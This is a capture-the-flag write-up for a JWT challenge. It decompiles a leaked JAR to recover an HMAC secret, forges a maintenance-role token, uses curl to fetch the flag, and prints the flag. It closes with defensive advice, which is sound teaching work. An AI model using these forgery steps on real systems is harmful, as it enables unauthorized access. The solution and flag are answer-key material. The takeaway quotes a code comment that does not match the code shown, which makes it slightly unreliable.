**🌐 English · [Español](README.es.md)**

# 05 · Maintenance token

> The JAR they left on the tools page contains the recipe for the key that guards the flag.

| | |
|---|---|
| **Tactic** | Credential Access (TA0006) |
| **Technique** | T1552 — Unsecured Credentials |
| **Difficulty** | Medium |
| **Points** | 65 |
| **Author** | Paula Romero ([PaulaR17](https://github.com/PaulaR17)) |

![cover](./cover.jpg)

---

## Scenario

During a security incident, Synarchy activated its internal maintenance console. The portal (`/portal/`) appears access-controlled, but the engineers left internal build artifacts publicly reachable. Those artifacts contain the exact logic the server uses to derive its signing secret. Your goal: understand the validation chain, reconstruct the secret, forge a maintenance-role JWT, and retrieve the incident report.

---

## What you're given

A running web application. No credentials, no source code handed to you directly. The entry point is the site root.

---

## Recon

### 1. Browse the public surface

The site has several pages reachable without authentication:

| Path | Content |
|---|---|
| `/` | Landing page |
| `/status/` | System status — **key hint here** |
| `/docs/` | Documentation |
| `/tools/` | Internal build artifacts |
| `/old/` | Always 403 (deliberate trap — ignore it) |
| `/portal/` | Protected — requires a maintenance-role JWT |

### 2. Read `/status/` source

View the HTML source of `/status/`. Near the bottom you find a comment:

```html
<!-- session: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYXVkaXQiLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3NzAwNDk3MDgsImV4cCI6MTc3MDY1NDUwOH0.z_7aD7okIwKmlBALxENIoKOB6qrx6xN-5K8YIgZkN94 -->
```

Decode the payload (base64url the middle segment):

```json
{"user":"audit","role":"guest","iat":1770049708,"exp":1770654508}
```

The algorithm is **HS256** and the role is `guest`. The status page text tells you:

> Access to the internal console is restricted to maintenance sessions (`maintenance`). Standard sessions do not have sufficient privileges.

So you need a JWT with `"role":"maintenance"`. You also need the HMAC-SHA256 signing secret.

### 3. Hit `/portal/`

```http
GET /portal/ HTTP/1.1
```

```
Maintenance privileges required.
```

Confirmed: you need a valid JWT, not just any token.

### 4. Find the JAR at `/tools/`

The `/tools/` page lists an artifact:

```
MaintenanceTokenGen.jar   (download link)
readme.txt                (download link)
```

`readme.txt` drops a deliberate hint: *"Some builds include placeholder logic or non-functional helper methods."* That is a nudge to read the code carefully rather than just run the JAR.

---

## Step-by-step solution

### Step 1 — Decompile the JAR

Download `MaintenanceTokenGen.jar` and decompile it with **jadx**, **CFR**, or **procyon**:

```bash
# jadx (GUI or CLI)
jadx MaintenanceTokenGen.jar -d out/

# or CFR
java -jar cfr.jar MaintenanceTokenGen.jar --outputdir out/
```

You will find one class: `TokenGen`.

### Step 2 — Read `TokenGen.java` carefully

```java
public class TokenGen {

    // Pista falsa (trampa):
    private static final String DECOY = "subnode-04";   // <-- decoy, ignore

    private static final String BASE = "synarchy-maint";
    private static final String SALT = "subnode-05";    // <-- real value

    public static String buildSecret() throws Exception {
        String raw = BASE + ":" + SALT;   // "synarchy-maint:subnode-05"
        String md5 = md5Hex(raw);
        return md5.substring(0, 16);      // first 16 hex chars of the MD5
    }

    // Trampa extra: función que parece útil pero devuelve basura
    public static String debugSecret() throws Exception {
        return md5Hex(BASE + ":" + DECOY).substring(0, 16);  // uses subnode-04 (wrong!)
    }
}
```

Two things to notice:

1. `DECOY = "subnode-04"` is used only in `debugSecret()`, which the comment explicitly labels as a trap. If you run the JAR's `main()` it prints nothing useful — it says "This tool is not intended to run standalone."
2. `buildSecret()` is the real derivation: `md5("synarchy-maint:subnode-05")`, take the first 16 hex characters.

The server (`server.js`) confirms this exactly:

```javascript
function buildSecret() {
  const raw = "synarchy-maint:subnode-05";
  const md5 = crypto.createHash("md5").update(raw, "utf8").digest("hex");
  return md5.substring(0, 16);
}
```

### Step 3 — Compute the secret

```python
import hashlib
secret = hashlib.md5(b"synarchy-maint:subnode-05").hexdigest()[:16]
print(secret)
```

**Output:**

```
7899c32adb049c86
```

That is the HMAC signing key. (If you had used `subnode-04` instead — the decoy — you would get a different 16-char string and every token you forge would fail verification with `Invalid token`.)

### Step 4 — Forge the maintenance JWT

**Option A — PyJWT (Python):**

```python
import jwt  # pip install PyJWT

SECRET = "7899c32adb049c86"
token = jwt.encode({"role": "maintenance"}, SECRET, algorithm="HS256")
print(token)
```

Real output from running this:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoibWFpbnRlbmFuY2UifQ.9Py_x0eCyEBRNirxCzH5OIZwYfFttD0xAsbrngiVbe0
```

**Option B — jwt.io (browser):**

1. Go to [jwt.io](https://jwt.io).
2. Select **HS256**.
3. Set the header to `{"alg":"HS256","typ":"JWT"}`.
4. Set the payload to `{"role":"maintenance"}`.
5. Set the secret to `7899c32adb049c86` (make sure "secret base64 encoded" is **unchecked**).
6. Copy the encoded JWT from the left panel.

### Step 5 — Send the token and retrieve the flag

The server accepts the JWT either as a `Bearer` header or a `token` cookie:

```bash
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoibWFpbnRlbmFuY2UifQ.9Py_x0eCyEBRNirxCzH5OIZwYfFttD0xAsbrngiVbe0"

# Via Authorization header
curl -H "Authorization: Bearer $TOKEN" http://<host>/portal/flag.txt

# Via cookie (also works)
curl -H "Cookie: token=$TOKEN" http://<host>/portal/flag.txt
```

The server validates with:

```javascript
const payload = jwt.verify(token, buildSecret(), { algorithms: ["HS256"] });
if (payload.role !== "maintenance") {
  return res.status(403).send("Maintenance privileges required.");
}
```

Both checks pass: signature is valid (correct secret), and `payload.role === "maintenance"`. The flag is served.

---

## Flag

```
flag{JWT_M41NT3N4NC3_UNL0CK3D}
```

---

## Defensive takeaway

This challenge demonstrates several compounding weaknesses, any one of which would have prevented the exploit:

1. **Do not ship secret-derivation logic in client-distributable artifacts.** The JAR is publicly downloadable. It contains the exact algorithm and all parameters needed to reconstruct the signing key. Once an attacker has `buildSecret()`, the game is over.

2. **Do not derive JWT signing secrets from short, static, guessable strings.** `md5("synarchy-maint:subnode-05")` is a 128-bit hash of a known-structure string. The output is only 64 bits (16 hex chars used). NIST SP 800-107 and RFC 7518 §3.2 both require HMAC-SHA256 keys to be at least 256 bits of high-entropy random data, generated server-side and never exposed.

3. **A decoy does not substitute for real secret hygiene.** `debugSecret()` using `subnode-04` might slow down a careless attacker for a few minutes, but anyone who reads the code to the end sees the comment `// <- el bueno` next to `subnode-05`. Security through obscurity is not security.

4. **HS256 with a recoverable key is equivalent to no authentication.** If the key is known, anyone can forge any payload (`role`, `admin`, `iat`, `exp`, etc.) without any interaction with the server.

**Fix:** Generate the JWT secret as `crypto.randomBytes(32)` at first run, store it in a secrets manager or environment variable, and never include any part of the derivation in distributed code.

---

## Tools used

| Tool | Purpose |
|---|---|
| Browser / DevTools | Browsing the site, reading HTML source comments |
| dirb / ffuf | Directory enumeration to discover `/tools/` |
| jadx (or CFR / procyon) | Decompiling `MaintenanceTokenGen.jar` |
| Python `hashlib` | Computing `md5("synarchy-maint:subnode-05")[:16]` |
| PyJWT / jwt.io | Forging the HS256-signed maintenance JWT |
| curl | Sending the forged token and retrieving the flag |
